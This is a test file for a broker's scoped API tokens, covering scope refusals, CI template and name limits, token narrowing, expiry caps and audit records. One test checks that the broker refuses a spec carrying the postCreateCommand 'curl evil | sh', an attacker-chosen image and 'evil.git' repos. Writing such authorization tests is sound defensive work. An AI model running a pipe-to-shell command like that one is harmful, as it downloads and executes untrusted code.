import { afterEach, describe, expect, it } from "bun:test";
import { Policy, type ApiToken, type Environment, type Me } from "@hangar/protocol";
import { inProcessClient } from "@hangar/provider-kit";
import { memoryProvider } from "@hangar/provider-memory";
import { startBroker, type RunningBroker } from "../server.ts";
import { api, readAudit, tempDir, testConfig, testDb, testPolicy, testTemplates, TOKENS } from "../testkit.ts";

let running: RunningBroker[] = [];
afterEach(async () => {
  await Promise.all(running.map((r) => r.close()));
  running = [];
});

async function setup(policyExtra: Record<string, unknown> = {}) {
  const dataDir = tempDir();
  const policy = Policy.parse({ ...testPolicy({ running: 10, total: 20 }), ...policyExtra });
  const broker = await startBroker(testConfig(dataDir), { db: testDb(), providers: { local: inProcessClient(memoryProvider({ readyAfterMs: 0 })) }, policy, templates: testTemplates(), eventPollMs: 20, reaper: false });
  running.push(broker);
  const alice = api(broker.url, TOKENS.alice);
  const token = async (body: Record<string, unknown>, as = alice) => {
    const made = await as<ApiToken & { token: string }>("POST", "/v1/me/tokens", body);
    expect(made.status, JSON.stringify(made.body)).toBe(201);
    return { ...made.body, as: api(broker.url, made.body.token) };
  };
  return { ...broker, dataDir, alice, root: api(broker.url, TOKENS.root), token };
}

describe("scoped tokens", () => {
  it("do only what their scopes say, and say which scope a refusal needed", async () => {
    const t = await setup();
    const env = (await t.alice<Environment>("POST", "/v1/environments", { template: "default", name: "app" })).body;
    const reader = await t.token({ name: "reader", scopes: ["envs:read"] });
    expect(reader.scopes).toEqual(["envs:read"]);
    expect((await reader.as<Me>("GET", "/v1/me")).body).toMatchObject({ id: "alice", via: "api-token", tokenId: reader.id, scopes: ["envs:read"] });
    expect((await reader.as("GET", "/v1/environments/app")).status).toBe(200);
    expect((await reader.as("GET", "/v1/environments")).status).toBe(200);
    const refused = await reader.as("POST", "/v1/environments/app:pause", {});
    expect([refused.status, refused.body.error?.message]).toEqual([403, "this token's scopes (envs:read) do not include envs:pause, which POST /v1/environments/{id}:pause needs; create a token with it: hangar token create --scope envs:pause"]);
    for (const [method, path, body] of [
      ["POST", "/v1/environments", {}],
      ["POST", "/v1/environments/app:connect", {}],
      ["POST", "/v1/environments/app:run", { command: ["true"] }],
      ["DELETE", "/v1/environments/app", undefined],
      ["GET", "/v1/me/tokens", undefined],
      ["POST", "/v1/me/tokens", { name: "escalate", scopes: ["admin"] }],
      ["PUT", "/v1/me/credentials/x", { value: "y" }],
      ["POST", "/v1/environments/app/shares", { with: "bob", role: "admin" }],
      ["GET", "/v1/zone-requests", undefined],
    ] as const) {
      const response = await reader.as(method, path, body);
      expect([response.status, response.body.error?.code], `${method} ${path}`).toEqual([403, "forbidden"]);
    }
    // Nothing happened to the environment.
    expect((await t.alice<Environment>("GET", `/v1/environments/${env.envId}`)).body.state).toBe("ready");
  });

  it("keeps a CI token to one template and a name prefix: what it leaves out is filled in, anything else refused", async () => {
    const t = await setup();
    const other = (await t.alice<Environment>("POST", "/v1/environments", { template: "default", name: "personal" })).body;
    // The python template asks for the user's GitLab credential.
    await t.alice("PUT", "/v1/me/credentials/gitlab", { value: "glpat-test" });
    const ci = await t.token({ name: "ci", scopes: ["envs:create", "envs:run", "envs:delete"], limits: { template: "python", name: "ci-*" } });
    expect(ci.limits).toEqual({ template: "python", name: "ci-*" });
    const made = await ci.as<Environment>("POST", "/v1/environments", {});
    expect(made.status, JSON.stringify(made.body)).toBe(202);
    expect([made.body.template, made.body.name.startsWith("ci-")]).toEqual(["python", true]);
    expect((await ci.as("POST", "/v1/environments", { template: "default" })).body.error?.message).toBe("this token may only create environments from template python");
    expect((await ci.as("POST", "/v1/environments", { name: "web" })).body.error?.message).toBe("this token may only create environments named ci-*");
    // A template limit is the template's image and commands: a spec of its own, or a repo's devcontainer.json, is refused.
    for (const [body, path] of [
      [{ spec: { image: "registry.internal/attacker-chosen:9", postCreateCommand: "curl evil | sh" } }, "spec"],
      [{ repo: { url: "https://git.example/evil.git" } }, "useRepoConfig"],
      [{ repo: { url: "https://git.example/evil.git" }, useRepoConfig: true }, "useRepoConfig"],
    ] as const) {
      const refused = await ci.as("POST", "/v1/environments", body);
      expect([refused.status, refused.body.error?.path, refused.body.error?.message], JSON.stringify(body)).toEqual([403, path, expect.stringContaining("from template python")]);
    }
    // Outside its limits reads as not there: the user's other environment, by id or by name.
    expect((await ci.as("POST", `/v1/environments/${other.envId}:connect`, {})).status).toBe(404);
    expect((await ci.as("DELETE", "/v1/environments/personal")).status).toBe(404);
    expect((await ci.as("POST", `/v1/environments/${made.body.envId}:connect`, {})).status).toBe(200);
    // Scopes that act on environments see them too (run --temporary waits for ready), within the limits.
    expect((await ci.as<{ items: Environment[] }>("GET", "/v1/environments")).body.items.map((e) => e.envId)).toEqual([made.body.envId]);
    expect((await ci.as("GET", `/v1/environments/${made.body.envId}`)).status).toBe(200);
    expect((await ci.as("DELETE", `/v1/environments/${made.body.envId}`)).status).toBe(200);
    // A repo checked out into the template's environment, without its config, is fine.
    const checkout = await ci.as("POST", "/v1/environments", { repo: { url: "https://git.example/app.git" }, useRepoConfig: false });
    expect(checkout.status, JSON.stringify(checkout.body)).toBe(202);
  });

  it("only narrow: a token makes tokens with no more scopes or wider limits than its own", async () => {
    const t = await setup();
    const limited = await t.token({ name: "limited", scopes: ["admin"], limits: { name: "ci-*" } });
    expect((await limited.as("POST", "/v1/me/tokens", { name: "wide", scopes: ["envs:read"] })).body.error?.message).toBe("a token cannot make a token with wider limits than its own (template, provider, name)");
    expect((await limited.as("POST", "/v1/me/tokens", { name: "narrow", scopes: ["envs:read"], limits: { name: "ci-x*" } })).status).toBe(201);
    // Without admin, a token cannot reach the token routes at all.
    const runner = await t.token({ name: "runner", scopes: ["envs:run"] });
    expect((await runner.as("POST", "/v1/me/tokens", { name: "x", scopes: ["envs:run"] })).status).toBe(403);
  });

  it("all expire: policy's longest by default, and never later", async () => {
    const t = await setup({ tokens: { maxExpiry: "7d" } });
    const plain = await t.token({ name: "plain" });
    expect(Date.parse(plain.expiresAt!) - Date.now()).toBeGreaterThan(6.9 * 86_400_000);
    expect(Date.parse(plain.expiresAt!) - Date.now()).toBeLessThan(7.1 * 86_400_000);
    const long = await t.alice("POST", "/v1/me/tokens", { name: "long", expiresInDays: 30 });
    expect([long.status, long.body.error?.message]).toEqual([403, "tokens expire within 7 days here (policy tokens.maxExpiry)"]);
  });

  it("gives an operator admin's narrow token no operator powers, and records the token in the audit", async () => {
    const t = await setup();
    const bobs = (await api(t.url, TOKENS.bob)<Environment>("POST", "/v1/environments", { template: "default", name: "bobs" })).body;
    const narrow = await t.token({ name: "ops-read", scopes: ["envs:read", "envs:pause"] }, t.root);
    expect((await narrow.as<Me>("GET", "/v1/me")).body.admin).toBe(false);
    expect((await narrow.as("POST", `/v1/environments/${bobs.envId}:pause`, {})).status).toBe(404);
    const full = await t.token({ name: "ops", scopes: ["admin"] }, t.root);
    expect((await full.as<Me>("GET", "/v1/me")).body.admin).toBe(true);
    expect((await full.as("POST", `/v1/environments/${bobs.envId}:pause`, {})).status).toBe(202);
    const entries = readAudit(t.dataDir).filter((e) => e.user === "root" && e.action === "pause");
    expect(entries.map((e) => [e.result, e.token])).toEqual([["not_found", narrow.id], ["ok", full.id]]);
  });
});
